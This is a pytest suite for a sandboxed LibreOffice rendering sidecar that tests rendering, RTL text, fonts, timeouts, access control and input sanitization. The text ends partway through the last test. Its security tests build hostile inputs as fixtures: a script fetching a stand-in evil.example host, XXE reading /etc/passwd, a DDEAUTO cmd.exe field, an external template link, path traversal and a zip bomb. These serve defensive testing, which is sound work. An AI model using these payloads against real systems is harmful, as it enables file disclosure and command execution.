"""Post-v1 Phase 3: Isolated Headless LibreOffice Visual Rendering Sidecar Test Suite.

Covers all 15 acceptance areas required by Phase 3 (§6):
1. Supported `.docx` multi-page visual rendering (PDF + PNG inspection via `pypdf` & `Pillow`)
2. Supported `.xlsx` multi-sheet visual rendering
3. Supported `.pptx` multi-slide visual rendering
4. Supported `.html` sanitized offline print adapter (`html-offline-sanitized-v1`)
5. Unsupported format handling (`xml`, `md`, `json`) + preserved Tier-1 structural preview
6. Multi-page output ordering, dimensions, SHA-256 digests, and out-of-range page `404`
7. Dari (`fa-AF`) and Pashto (`ps-AF`) RTL candidate translation rendering
8. Font availability & missing-font substitution telemetry + honest limitation reporting
9. Subprocess timeout enforcement + process-group child termination (`os.killpg`)
10. Adversarial input rejection (oversized, corrupt ZIP, encrypted OOXML, OLE2, macros, XXE, traversal, zip bomb, DDE/external rel neutralization)
11. Unconditional temporary directory cleanup on success, error, crash, and timeout + path redaction
12. RBAC, tenant isolation, assignment scoping, and client-portal denial across all preview & artifact download routes
13. Source artifact immutability, non-mutation of `ExportDelivery`, and edit-staleness watermark detection
14. Tier-1 structural preview non-regression across all 7 formats (with sidecar online & unconfigured)
15. Migration `0014_visual_rendering_sidecar` fail-closed downgrade guard and reversible upgrade/downgrade
"""

from __future__ import annotations

import hashlib
import io
import json
import os
import socket
import stat
import sys
import threading
import time
import zipfile
from pathlib import Path
from typing import Any, Iterator

from alembic import command
from alembic.config import Config as AlembicConfig
import docx
from docx.enum.text import WD_BREAK
from docx.shared import Pt
from fastapi.testclient import TestClient
import openpyxl
from PIL import Image, ImageStat
from pptx import Presentation
from pypdf import PdfReader
import pytest
from sqlalchemy import func, select
from sqlalchemy.orm import Session
import uvicorn

from app.config import DEFAULT_DEV_DEMO_PASSWORD, Settings
from app.db.models import (
    Artifact,
    ExportDelivery,
    Organisation,
    ProcessingJob,
    User,
    VisualPreviewPage,
    VisualPreviewRender,
)
from app.db.session import create_db_engine
from app.main import create_app
from app.security.auth import hash_password
from app.services.visual_preview_service import (
    VISUAL_FORMAT_CAPABILITY_MATRIX,
    get_backend_visual_format_capability,
)
from tmu_render_sidecar.app import create_sidecar_app
from tmu_render_sidecar.capability_matrix import (
    get_visual_format_capability,
    list_visual_format_capabilities,
)
from tmu_render_sidecar.config import SidecarSettings
from tmu_render_sidecar.security_guard import (
    OLE2_MAGIC,
    SidecarSecurityError,
    validate_and_sanitize_render_input,
)
from tmu_render_sidecar.soffice_runner import execute_sandboxed_render_job

HARNESS_SCRIPT = Path(__file__).resolve().parents[1] / "fixtures" / "soffice_test_harness.py"
BACKEND_DIR = Path(__file__).resolve().parents[2]
REPO_ROOT = BACKEND_DIR.parent


@pytest.fixture()
def soffice_wrapper(tmp_path: Path) -> Path:
    """Create a POSIX executable wrapper invoking `soffice_test_harness.py` via active venv Python."""
    wrapper = tmp_path / "bin" / "soffice_harness"
    wrapper.parent.mkdir(parents=True, exist_ok=True)
    wrapper.write_text(
        f'#!/bin/sh\nexec "{sys.executable}" "{HARNESS_SCRIPT}" "$@"\n',
        encoding="utf-8",
    )
    wrapper.chmod(0o755)
    return wrapper


def _build_multipage_docx(
    *,
    pages_text: list[str],
    font_name: str = "DejaVu Sans",
    secondary_font_name: str | None = None,
) -> bytes:
    d = docx.Document()
    for idx, txt in enumerate(pages_text):
        h = d.add_heading(f"Section {idx + 1}", level=1)
        for run in h.runs:
            run.font.name = font_name
        p = d.add_paragraph()
        r1 = p.add_run(txt)
        r1.font.name = font_name
        r1.font.size = Pt(12)
        if secondary_font_name:
            r2 = p.add_run(" [Proprietary Font Run]")
            r2.font.name = secondary_font_name
        tbl = d.add_table(rows=1, cols=2)
        tbl.cell(0, 0).text = f"Cell A{idx + 1}"
        tbl.cell(0, 1).text = txt[:40]
        if idx < len(pages_text) - 1:
            br_p = d.add_paragraph()
            br_p.add_run().add_break(WD_BREAK.PAGE)
    buf = io.BytesIO()
    d.save(buf)
    return buf.getvalue()


def _build_multisheet_xlsx() -> bytes:
    wb = openpyxl.Workbook()
    ws1 = wb.active
    ws1.title = "BudgetSummary"
    ws1["A1"] = "Ministry Allocation"
    ws1["B1"] = "بودجه سالانه وزارت"
    ws2 = wb.create_sheet("RegionalBreakdown")
    ws2["A1"] = "Kabul Province"
    ws2["B1"] = "ولایت کابل — د کابل ولایت"
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def _build_multislide_pptx() -> bytes:
    prs = Presentation()
    layout = prs.slide_layouts[1]
    slides_data = [
        ("Slide One Title", "Overview of national translation governance"),
        ("Slide Two Dari", "بررسی کیفیت ترجمه دری با پروفایل امنیتی"),
        ("Slide Three Pashto", "د پښتو ژباړې د کیفیت او بڼې ارزونه"),
    ]
    for title_txt, body_txt in slides_data:
        slide = prs.slides.add_slide(layout)
        slide.shapes.title.text = title_txt
        slide.placeholders[1].text = body_txt
    buf = io.BytesIO()
    prs.save(buf)
    return buf.getvalue()


def _assert_png_non_blank_and_valid(png_bytes: bytes, *, min_width: int = 400, min_height: int = 300) -> tuple[int, int]:
    assert png_bytes.startswith(b"\x89PNG\r\n\x1a\n")
    with Image.open(io.BytesIO(png_bytes)) as im:
        assert im.format == "PNG"
        w, h = im.size
        assert w >= min_width and h >= min_height
        gray = im.convert("L")
        stat_info = ImageStat.Stat(gray)
        # Non-zero pixel stddev proves rendered visible glyphs/borders (never an all-white blank page)
        assert stat_info.stddev[0] > 2.0, f"Rendered PNG appears blank (stddev={stat_info.stddev[0]})"
        return w, h


def test_capability_matrix_parity_between_backend_and_sidecar() -> None:
    """Verify 100% parity between sidecar and backend capability matrices across all formats."""
    sidecar_caps = {item["format"]: item for item in list_visual_format_capabilities()}
    assert set(sidecar_caps.keys()) == {
        "docx",
        "xlsx",
        "pptx",
        "html",
        "xml",
        "md",
        "json",
        "idml",
        "xliff",
        "yaml",
        "po",
        "pot",
        "resx",
        "android_resources",
        "apple_strings",
        "apple_stringsdict",
        "xcstrings",
        "sdlxliff",
        "mqxliff",
        "mxliff",
        "txlf",
        "xliff2",
        "xliff21",
        "xliff22",
    }
    assert set(VISUAL_FORMAT_CAPABILITY_MATRIX.keys()) == set(sidecar_caps.keys())

    for fmt, sc in sidecar_caps.items():
        be = get_backend_visual_format_capability(fmt)
        assert be["support_status"] == sc["support_status"]
        assert be["supported"] == sc["supported"]
        assert be["adapter_id"] == sc["adapter_id"]
        assert be["fidelity_tier"] == sc["fidelity_tier"]

    assert get_visual_format_capability("docx").support_status == "supported_native"
    assert get_visual_format_capability("xlsx").support_status == "supported_native"
    assert get_visual_format_capability("pptx").support_status == "supported_native"
    assert get_visual_format_capability("html").support_status == "supported_via_adapter"
    assert get_visual_format_capability("html").adapter_id == "html-offline-sanitized-v1"
    for unsup in ("xml", "md", "markdown", "json", "idml", "xliff", "xliff2", "yaml"):
        assert get_visual_format_capability(unsup).support_status == "unsupported"
        assert get_visual_format_capability(unsup).supported is False


def test_sidecar_honest_unavailability_auth_and_hash_verification(tmp_path: Path) -> None:
    """Verify sidecar rejects missing auth (`401`), hash mismatch (`400`), and reports missing soffice (`503`)."""
    token = "s" * 40
    cfg = SidecarSettings(
        shared_token=token,
        soffice_bin=str(tmp_path / "missing_soffice"),
        work_root=tmp_path / "work",
    )
    sidecar_client = TestClient(create_sidecar_app(cfg))

    health = sidecar_client.get("/health")
    assert health.status_code == 503
    assert health.json()["ready"] is False
    assert health.json()["environment"]["libreoffice_available"] is False

    # Missing or wrong token -> 401
    docx_bytes = _build_multipage_docx(pages_text=["Hello world"])
    unauth = sidecar_client.post(
        "/v1/render",
        data={"declared_format": "docx"},
        files={"file": ("doc.docx", docx_bytes, "application/octet-stream")},
    )
    assert unauth.status_code == 401
    assert unauth.json()["error_code"] == "RENDER_AUTH_REJECTED"

    # SHA-256 mismatch -> 400
    bad_sha = sidecar_client.post(
        "/v1/render",
        headers={"X-TMU-Render-Token": token},
        data={"declared_format": "docx", "expected_sha256": "0" * 64},
        files={"file": ("doc.docx", docx_bytes, "application/octet-stream")},
    )
    assert bad_sha.status_code == 400
    assert bad_sha.json()["error_code"] == "RENDER_INPUT_HASH_MISMATCH"

    # Missing soffice binary -> honest 503 RENDER_WORKER_UNAVAILABLE and clean work_root
    unavail = sidecar_client.post(
        "/v1/render",
        headers={"X-TMU-Render-Token": token},
        data={"declared_format": "docx", "expected_sha256": hashlib.sha256(docx_bytes).hexdigest()},
        files={"file": ("doc.docx", docx_bytes, "application/octet-stream")},
    )
    assert unavail.status_code == 503
    assert unavail.json()["error_code"] == "RENDER_WORKER_UNAVAILABLE"


def test_sidecar_renders_docx_xlsx_pptx_html_multipage_rtl_and_font_telemetry(
    tmp_path: Path,
    soffice_wrapper: Path,
) -> None:
    """Areas #1, #2, #3, #4, #6, #7, #8: Multi-format PDF+PNG rendering, RTL Dari/Pashto, HTML adapter & font telemetry."""
    work_root = tmp_path / "sidecar_work"
    cfg = SidecarSettings(
        shared_token="t" * 40,
        soffice_bin=str(soffice_wrapper),
        work_root=work_root,
        default_dpi=144,
    )

    # 1. Multi-page DOCX with Dari ('پ','گ','ی'), Pashto ('ښ','ځ','ډ'), installed 'DejaVu Sans', and missing 'B Nazanin'
    docx_bytes = _build_multipage_docx(
        pages_text=[
            "Page 1 English & Dari: پیمان همکاری گمرکی و ترجمه اسناد رسمی",
            "Page 2 Pashto RTL: د پښتو ژباړې ځانګړی ډول او رسمي سندونه",
            "Page 3 Final Verification Summary Table",
        ],
        font_name="DejaVu Sans",
        secondary_font_name="B Nazanin",
    )
    res_docx = execute_sandboxed_render_job(
        raw_bytes=docx_bytes,
        declared_format="docx",
        settings=cfg,
        target_rtl=True,
        requested_dpi=144,
    )
    assert res_docx.support_status == "supported_native"
    assert res_docx.raster_bundle.page_count == 3
    pdf_reader = PdfReader(io.BytesIO(res_docx.raster_bundle.pdf_bytes))
    assert len(pdf_reader.pages) == 3

    seen_page_hashes: set[str] = set()
    for idx, pg in enumerate(res_docx.raster_bundle.pages, start=1):
        assert pg.page_number == idx
        w, h = _assert_png_non_blank_and_valid(pg.png_bytes, min_width=1000, min_height=1300)
        assert (w, h) == (pg.width_px, pg.height_px)
        assert hashlib.sha256(pg.png_bytes).hexdigest() == pg.sha256
        seen_page_hashes.add(pg.sha256)
    assert len(seen_page_hashes) == 3

    # Font telemetry assertions (#8)
    ft = res_docx.font_telemetry
    assert "B Nazanin" in ft["requested_document_fonts"]
    assert "DejaVu Sans" in ft["requested_document_fonts"]
    assert "B Nazanin" in ft["missing_document_fonts"]
    assert "DejaVu Sans" in ft["available_document_fonts"]
    assert ft["substitution_likely"] is True
    assert "DejaVu Sans" in ft["rtl_dari_pashto_capable_families"]
    assert "DejaVuSans" in ft["pdf_embedded_fonts"]
    assert any("LibreOffice" in lim for lim in ft["detection_limitations"])
    assert list(work_root.iterdir()) == []

    # 2. Multi-sheet XLSX (#2)
    xlsx_bytes = _build_multisheet_xlsx()
    res_xlsx = execute_sandboxed_render_job(
        raw_bytes=xlsx_bytes,
        declared_format="xlsx",
        settings=cfg,
        target_rtl=True,
    )
    assert res_xlsx.support_status == "supported_native"
    assert res_xlsx.raster_bundle.page_count == 2
    assert len(PdfReader(io.BytesIO(res_xlsx.raster_bundle.pdf_bytes)).pages) == 2
    for pg in res_xlsx.raster_bundle.pages:
        _assert_png_non_blank_and_valid(pg.png_bytes, min_width=1000, min_height=700)
    assert list(work_root.iterdir()) == []

    # 3. Multi-slide PPTX (#3 & #6)
    pptx_bytes = _build_multislide_pptx()
    res_pptx = execute_sandboxed_render_job(
        raw_bytes=pptx_bytes,
        declared_format="pptx",
        settings=cfg,
        target_rtl=True,
    )
    assert res_pptx.support_status == "supported_native"
    assert res_pptx.raster_bundle.page_count == 3
    for pg in res_pptx.raster_bundle.pages:
        w, h = _assert_png_non_blank_and_valid(pg.png_bytes, min_width=800, min_height=450)
        assert w > h  # Widescreen 16:9 slide geometry preserved
    assert list(work_root.iterdir()) == []

    # 4. Sanitized Offline HTML Adapter (#4)
    adversarial_html = """<!DOCTYPE html>
    <html>
      <head>
        <meta http-equiv="refresh" content="0;url=https://evil.example/">
        <link rel="stylesheet" href="https://evil.example/steal.css">
        <style>
          @import url("https://evil.example/font.css");
          body { background-image: url('https://evil.example/beacon.png'); font-family: sans-serif; }
        </style>
        <script>fetch('https://evil.example/pwn')</script>
      </head>
      <body onload="alert(1)">
        <h1>گزارش رسمی ترجمه — پښتو او دري</h1>
        <p>Safe offline paragraph content rendered through adapter.</p>
        <img src="https://evil.example/tracker.png" onerror="alert(2)">
        <iframe src="file:///etc/passwd"></iframe>
      </body>
    </html>""".encode("utf-8")

    san_html = validate_and_sanitize_render_input(
        adversarial_html,
        "html",
        cfg,
        target_rtl=True,
    )
    san_str = san_html.sanitized_bytes.decode("utf-8")
    assert "<script" not in san_str.lower()
    assert "<iframe" not in san_str.lower()
    assert "evil.example" not in san_str
    assert "onload" not in san_str.lower()
    assert "onerror" not in san_str.lower()
    assert san_html.adapter_id == "html-offline-sanitized-v1"
    assert san_html.sanitized_external_refs_count >= 4

    res_html = execute_sandboxed_render_job(
        raw_bytes=adversarial_html,
        declared_format="html",
        settings=cfg,
        target_rtl=True,
    )
    assert res_html.support_status == "supported_via_adapter"
    assert res_html.adapter_id == "html-offline-sanitized-v1"
    assert res_html.raster_bundle.page_count >= 1
    assert any("html-offline-sanitized-v1" in w for w in res_html.warnings)
    _assert_png_non_blank_and_valid(res_html.raster_bundle.pages[0].png_bytes)
    assert list(work_root.iterdir()) == []


def test_sidecar_security_guard_adversarial_inputs_timeout_crash_and_cleanup(
    tmp_path: Path,
    soffice_wrapper: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Areas #5, #9, #10, #11: Rejects encrypted/macro/XXE/bomb/oversized inputs, kills timeout PGID, redacts paths & cleans temp."""
    work_root = tmp_path / "sec_work"
    cfg = SidecarSettings(
        shared_token="k" * 40,
        soffice_bin=str(soffice_wrapper),
        work_root=work_root,
        max_input_bytes=512 * 1024,
        max_pdf_bytes=2 * 1024 * 1024,
        max_compression_ratio=100.0,
        conversion_timeout_seconds=1.2,
    )

    # Unsupported formats (#5)
    for unsup_fmt, sample in [
        ("xml", b"<root><item>Hello</item></root>"),
        ("md", b"# Heading\n\nParagraph"),
        ("json", b'{"greeting": "Hello"}'),
    ]:
        with pytest.raises(SidecarSecurityError) as exc_u:
            validate_and_sanitize_render_input(sample, unsup_fmt, cfg)
        assert exc_u.value.error_code == "VISUAL_PREVIEW_FORMAT_UNSUPPORTED"
        assert exc_u.value.http_status == 422

    # Oversized input (#10)
    with pytest.raises(SidecarSecurityError) as exc_big:
        validate_and_sanitize_render_input(b"PK\x03\x04" + b"A" * (600 * 1024), "docx", cfg)
    assert exc_big.value.error_code == "RENDER_INPUT_TOO_LARGE"
    assert exc_big.value.http_status == 413

    # Corrupt ZIP
    with pytest.raises(SidecarSecurityError) as exc_corrupt:
        validate_and_sanitize_render_input(b"PK\x03\x04corrupt_truncated_archive", "docx", cfg)
    assert exc_corrupt.value.error_code == "RENDER_ARCHIVE_CORRUPT"

    # Encrypted OOXML (OLE2 + EncryptedPackage marker) vs Legacy OLE2
    with pytest.raises(SidecarSecurityError) as exc_enc:
        validate_and_sanitize_render_input(OLE2_MAGIC + b"\x00" * 32 + b"EncryptedPackage", "docx", cfg)
    assert exc_enc.value.error_code == "RENDER_ENCRYPTED_DOCUMENT_UNSUPPORTED"

    with pytest.raises(SidecarSecurityError) as exc_ole:
        validate_and_sanitize_render_input(OLE2_MAGIC + b"\x00" * 64, "docx", cfg)
    assert exc_ole.value.error_code == "RENDER_LEGACY_BINARY_UNSUPPORTED"

    # Macro-enabled vbaProject.bin inside .docx
    clean_docx = _build_multipage_docx(pages_text=["Clean text"])
    macro_buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(clean_docx), "r") as zin, zipfile.ZipFile(
        macro_buf, "w", compression=zipfile.ZIP_DEFLATED
    ) as zout:
        for item in zin.infolist():
            zout.writestr(item.filename, zin.read(item.filename))
        zout.writestr("word/vbaProject.bin", b"VBA_MACRO_STREAM")
    with pytest.raises(SidecarSecurityError) as exc_macro:
        validate_and_sanitize_render_input(macro_buf.getvalue(), "docx", cfg)
    assert exc_macro.value.error_code == "RENDER_MACRO_DISALLOWED"

    # Path traversal entry inside archive
    trav_buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(clean_docx), "r") as zin, zipfile.ZipFile(
        trav_buf, "w", compression=zipfile.ZIP_DEFLATED
    ) as zout:
        for item in zin.infolist():
            zout.writestr(item.filename, zin.read(item.filename))
        zout.writestr("../escaped.xml", b"<x/>")
    with pytest.raises(SidecarSecurityError) as exc_trav:
        validate_and_sanitize_render_input(trav_buf.getvalue(), "docx", cfg)
    assert exc_trav.value.error_code == "RENDER_ARCHIVE_PATH_TRAVERSAL"

    # XXE <!ENTITY declaration inside word/document.xml
    xxe_buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(clean_docx), "r") as zin, zipfile.ZipFile(
        xxe_buf, "w", compression=zipfile.ZIP_DEFLATED
    ) as zout:
        for item in zin.infolist():
            if item.filename == "word/document.xml":
                zout.writestr(
                    item.filename,
                    b'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body></w:document>',
                )
            else:
                zout.writestr(item.filename, zin.read(item.filename))
    with pytest.raises(SidecarSecurityError) as exc_xxe:
        validate_and_sanitize_render_input(xxe_buf.getvalue(), "docx", cfg)
    assert exc_xxe.value.error_code == "RENDER_XML_ENTITY_OR_DTD_DISALLOWED"

    # Zip bomb high compression ratio (> 30:1)
    bomb_buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(clean_docx), "r") as zin, zipfile.ZipFile(
        bomb_buf, "w", compression=zipfile.ZIP_DEFLATED
    ) as zout:
        for item in zin.infolist():
            zout.writestr(item.filename, zin.read(item.filename))
        zout.writestr("word/media/zeros.bin", b"\x00" * (400 * 1024))
    with pytest.raises(SidecarSecurityError) as exc_bomb:
        validate_and_sanitize_render_input(bomb_buf.getvalue(), "docx", cfg)
    assert exc_bomb.value.error_code == "RENDER_ARCHIVE_RATIO_EXCEEDED"

    # External OOXML relationship + DDEAUTO field neutralization
    ext_dde_buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(clean_docx), "r") as zin, zipfile.ZipFile(
        ext_dde_buf, "w", compression=zipfile.ZIP_DEFLATED
    ) as zout:
        for item in zin.infolist():
            raw_entry = zin.read(item.filename)
            if item.filename == "word/document.xml":
                raw_entry = raw_entry.replace(
                    b"</w:body>",
                    b'<w:p><w:r><w:instrText>DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc"</w:instrText></w:r></w:p></w:body>',
                )
            elif item.filename == "word/_rels/document.xml.rels":
                raw_entry = raw_entry.replace(
                    b"</Relationships>",
                    b'<Relationship Id="rIdExt99" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/template.dotm" TargetMode="External"/></Relationships>',
                )
            zout.writestr(item.filename, raw_entry)
    san_ooxml = validate_and_sanitize_render_input(ext_dde_buf.getvalue(), "docx", cfg)
    assert san_ooxml.sanitized_external_refs_count == 1
    assert san_ooxml.neutralized_fields_count == 1
    with zipfile.ZipFile(io.BytesIO(san_ooxml.sanitized_bytes), "r") as zcheck:
        assert b"evil.example" not in zcheck.read("word/_rels/document.xml.rels")
        assert b"DDEAUTO" not in zcheck.read("word/document.xml")

    # Subprocess Timeout + Child Process Group Termination + Temp Cleanup (#9 & #11)
    timeout_docx = _build_multipage_docx(pages_text=["Trigger __FAULT_TIMEOUT_SLEEP__ hang"])
    t_start = time.monotonic()
    with pytest.raises(SidecarSecurityError) as exc_to:
        execute_sandboxed_render_job(raw_bytes=timeout_docx, declared_format="docx", settings=cfg)
    elapsed = time.monotonic() - t_start
    assert exc_to.value.error_code == "RENDER_TIMEOUT_EXCEEDED"
    assert exc_to.value.http_status == 504
    assert elapsed < 5.0
    assert list(work_root.iterdir()) == []

    # Subprocess Crash + Internal Path Redaction + Temp Cleanup (#11)
    crash_docx = _build_multipage_docx(pages_text=["Trigger __FAULT_CRASH_EXIT_1__ failure"])
    with pytest.raises(SidecarSecurityError) as exc_cr:
        execute_sandboxed_render_job(raw_bytes=crash_docx, declared_format="docx", settings=cfg)
    assert exc_cr.value.error_code == "RENDER_CONVERSION_FAILED"
    note = exc_cr.value.diagnostics.get("converter_note", "")
    assert "/tmp/internal_secret_dir" not in note
    assert "[redacted-path]" in note
    assert list(work_root.iterdir()) == []

    # Oversized PDF Output Rejection + Temp Cleanup (#10 & #11)
    huge_out_docx = _build_multipage_docx(pages_text=["Trigger __FAULT_OVERSIZED_PDF__ output"])
    with pytest.raises(SidecarSecurityError) as exc_huge:
        execute_sandboxed_render_job(raw_bytes=huge_out_docx, declared_format="docx", settings=cfg)
    assert exc_huge.value.error_code in {"RENDER_OUTPUT_LIMIT_EXCEEDED", "RENDER_CONVERSION_FAILED"}
    assert list(work_root.iterdir()) == []


class _LiveSidecarServer:
    """Runs `create_sidecar_app` over a real local TCP socket via `uvicorn` in a daemon thread."""

    def __init__(self, settings: SidecarSettings) -> None:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.bind(("127.0.0.1", 0))
        _, port = sock.getsockname()
        sock.close()
        self.port = port
        self.base_url = f"http://127.0.0.1:{port}"
        config = uvicorn.Config(
            create_sidecar_app(settings),
            host="127.0.0.1",
            port=port,
            log_level="error",
        )
        self._server = uvicorn.Server(config)
        self._thread = threading.Thread(target=self._server.run, daemon=True)

    def start(self) -> None:
        self._thread.start()
        deadline = time.monotonic() + 8.0
        while time.monotonic() < deadline:
            if self._server.started:
                return
            time.sleep(0.05)
        raise RuntimeError("Timed out starting live uvicorn sidecar test server")

    def stop(self) -> None:
        self._server.should_exit = True
        self._thread.join(timeout=5.0)


@pytest.fixture()
def live_sidecar_server(tmp_path: Path, soffice_wrapper: Path) -> Iterator[tuple[str, str]]:
    shared_token = "live-sidecar-shared-hmac-token-0123456789abcdef"
    sc_settings = SidecarSettings(
        shared_token=shared_token,
        soffice_bin=str(soffice_wrapper),
        work_root=tmp_path / "live_sidecar_work",
        default_dpi=120,
    )
    srv = _LiveSidecarServer(sc_settings)
    srv.start()
    try:
        yield srv.base_url, shared_token
    finally:
        srv.stop()


def _login_headers(client: TestClient, email: str, password: str = DEFAULT_DEV_DEMO_PASSWORD) -> dict[str, str]:
    resp = client.post("/api/v1/auth/login", json={"email": email, "password": password})
    assert resp.status_code == 200, resp.text
    token = resp.json()["access_token"]
    return {"Authorization": f"Bearer {token}"}


def test_end_to_end_cat_pipeline_rbac_tenant_isolation_immutability_and_tier1_non_regression(
    tmp_path: Path,
    live_sidecar_server: tuple[str, str],
) -> None:
    """Areas #5, #6, #7, #12, #13, #14: Real TCP sidecar + CAT worker + RBAC + tenant isolation + staleness + immutability."""
    sidecar_url, sidecar_token = live_sidecar_server
    db_path = tmp_path / "cat_phase3_e2e.db"
    settings = Settings(
        database_url=f"sqlite:///{db_path.as_posix()}",
        storage_root=tmp_path / "cat_store",
        require_authenticated_session=True,
        render_sidecar_url=sidecar_url,
        render_sidecar_shared_token=sidecar_token,
        render_worker_enabled=True,
        render_worker_poll_seconds=0.15,
    )
    app = create_app(settings)

    with TestClient(app) as client:
        pm_hdr = _login_headers(client, "pm@tmu.local")
        tr_hdr = _login_headers(client, "translator@tmu.local")
        rev_hdr = _login_headers(client, "reviewer@tmu.local")
        cli_hdr = _login_headers(client, "client@tmu.local")

        # Seed an unassigned translator in the same org AND an admin in a second org
        with app.state.db_manager.session_factory() as db:
            other_tr = User(
                organisation_id=settings.default_org_id,
                email="unassigned.linguist@tmu.local",
                display_name="Unassigned Linguist",
                role="translator",
                password_hash=hash_password(DEFAULT_DEV_DEMO_PASSWORD),
                is_active=True,
            )
            org2 = Organisation(slug="other-tenant", name="Other Tenant")
            db.add_all([other_tr, org2])
            db.flush()
            org2_admin = User(
                organisation_id=org2.id,
                email="admin@other-tenant.local",
                display_name="Other Tenant Admin",
                role="admin",
                password_hash=hash_password(DEFAULT_DEV_DEMO_PASSWORD),
                is_active=True,
            )
            db.add(org2_admin)
            db.commit()

        unassigned_hdr = _login_headers(client, "unassigned.linguist@tmu.local")
        org2_hdr = _login_headers(client, "admin@other-tenant.local")

        # Create Dari RTL project assigned specifically to translator@tmu.local and reviewer@tmu.local
        proj_resp = client.post(
            "/api/v1/projects",
            headers=pm_hdr,
            json={
                "name": "Phase 3 Dari Visual Preview Project",
                "source_locale": "en-US",
                "target_locale": "fa-AF",
                "default_translator_id": settings.default_translator_id,
                "default_reviewer_id": settings.default_reviewer_id,
            },
        )
        assert proj_resp.status_code in (200, 201), proj_resp.text
        project_id = proj_resp.json()["id"]

        # Upload 2-page .docx + .json + .md + .xml + .html into the project
        src_docx = _build_multipage_docx(
            pages_text=[
                "National Procurement Policy Overview and Governance Rules.",
                "Chapter Two: Regional Customs Verification Procedures.",
            ],
            font_name="DejaVu Sans",
            secondary_font_name="Calibri",
        )
        up_docx = client.post(
            f"/api/v1/projects/{project_id}/documents",
            headers=pm_hdr,
            files={"file": ("policy.docx", src_docx, "application/vnd.openxmlformats-officedocument.wordprocessingml.document")},
        )
        assert up_docx.status_code in (200, 201), up_docx.text
        doc_id = up_docx.json()["id"]

        # Capture source artifact SHA-256 and ExportDelivery count BEFORE any preview render (#13)
        with app.state.db_manager.session_factory() as db:
            src_art = db.scalar(select(Artifact).where(Artifact.project_id == project_id, Artifact.kind == "source"))
            assert src_art is not None
            initial_src_sha = src_art.sha256
            initial_exports_cnt = int(db.scalar(select(func.count(ExportDelivery.id))) or 0)

        # Translate Segment #1 into Dari + Pashto characters as the assigned translator
        segs_resp = client.get(f"/api/v1/documents/{doc_id}/segments", headers=tr_hdr)
        assert segs_resp.status_code == 200
        seg1 = segs_resp.json()["items"][0]
        save_resp = client.put(
            f"/api/v1/segments/{seg1['id']}/target",
            headers=tr_hdr,
            json={
                "target_text": "پالیسی تدارکات ملی و گمرکات — د پښتو او دري رسمي بڼه",
                "status": "draft",
                "based_on_revision_no": seg1["current_revision_no"],
                "idempotency_key": "phase3-save-1",
            },
        )
        assert save_resp.status_code == 200, save_resp.text

        # Trigger Tier-2 Visual Preview as Assigned Translator
        trig = client.post(
            f"/api/v1/documents/{doc_id}/visual-preview",
            headers=tr_hdr,
            json={"mode": "target", "dpi": 120},
        )
        assert trig.status_code == 202, trig.text
        render_id = trig.json()["latest_render"]["render_id"]

        # Poll GET /visual-preview until background worker completes over real HTTP to uvicorn sidecar
        final_state = None
        deadline = time.monotonic() + 12.0
        while time.monotonic() < deadline:
            poll = client.get(f"/api/v1/documents/{doc_id}/visual-preview?mode=target", headers=tr_hdr)
            assert poll.status_code == 200
            st = poll.json()["latest_render"]["status"]
            if st in {"succeeded", "failed"}:
                final_state = poll.json()
                break
            time.sleep(0.15)

        assert final_state is not None
        lr = final_state["latest_render"]
        assert lr["status"] == "succeeded", lr
        assert lr["is_stale"] is False
        assert lr["page_count"] == 2
        assert len(lr["pages"]) == 2
        assert "Calibri" in lr["font_telemetry"]["missing_document_fonts"]

        # Verify ProcessingJob & ArtifactStore ('preview') records
        with app.state.db_manager.session_factory() as db:
            pjob = db.get(ProcessingJob, lr["processing_job_id"])
            assert pjob is not None
            assert pjob.job_type == "render_preview"
            assert pjob.state == "succeeded"
            assert pjob.output_artifact_id == lr["pdf_artifact_id"]

            # Source artifact & ExportDelivery table remain 100% untouched (#13)
            src_art_after = db.get(Artifact, src_art.id)
            assert src_art_after is not None and src_art_after.sha256 == initial_src_sha
            assert int(db.scalar(select(func.count(ExportDelivery.id))) or 0) == initial_exports_cnt

        # Download verified PDF & PNG pages as Assigned Translator & Assigned Reviewer
        for ok_hdr in (tr_hdr, rev_hdr, pm_hdr):
            pdf_dl = client.get(lr["pdf_download_url"], headers=ok_hdr)
            assert pdf_dl.status_code == 200
            assert pdf_dl.headers["content-type"].startswith("application/pdf")
            assert len(PdfReader(io.BytesIO(pdf_dl.content)).pages) == 2

            p1_dl = client.get(lr["pages"][0]["image_url"], headers=ok_hdr)
            assert p1_dl.status_code == 200
            assert p1_dl.headers["content-type"].startswith("image/png")
            _assert_png_non_blank_and_valid(p1_dl.content, min_width=700, min_height=900)
            assert hashlib.sha256(p1_dl.content).hexdigest() == lr["pages"][0]["sha256"]

        # Out-of-bounds page 99 -> 404
        assert client.get(
            f"/api/v1/documents/{doc_id}/visual-preview/renders/{render_id}/pages/99.png",
            headers=tr_hdr,
        ).status_code == 404

        # Area #12: Strict RBAC & Tenant/Assignment Isolation across ALL routes + direct /artifacts/{id}/download!
        pdf_art_id = lr["pdf_artifact_id"]
        page1_art_id = lr["pages"][0]["artifact_id"]

        # Unauthenticated -> 401
        assert client.get(f"/api/v1/documents/{doc_id}/visual-preview").status_code == 401
        assert client.get(lr["pdf_download_url"]).status_code == 401
        assert client.get(lr["pages"][0]["image_url"]).status_code == 401

        # Cross-tenant Admin -> uniform 404
        assert client.get(f"/api/v1/documents/{doc_id}/visual-preview", headers=org2_hdr).status_code == 404
        assert client.post(f"/api/v1/documents/{doc_id}/visual-preview", headers=org2_hdr, json={"mode": "target"}).status_code == 404
        assert client.get(lr["pdf_download_url"], headers=org2_hdr).status_code == 404
        assert client.get(f"/api/v1/artifacts/{pdf_art_id}/download", headers=org2_hdr).status_code == 404

        # Unassigned same-org Translator -> uniform 404 (including direct artifact download!)
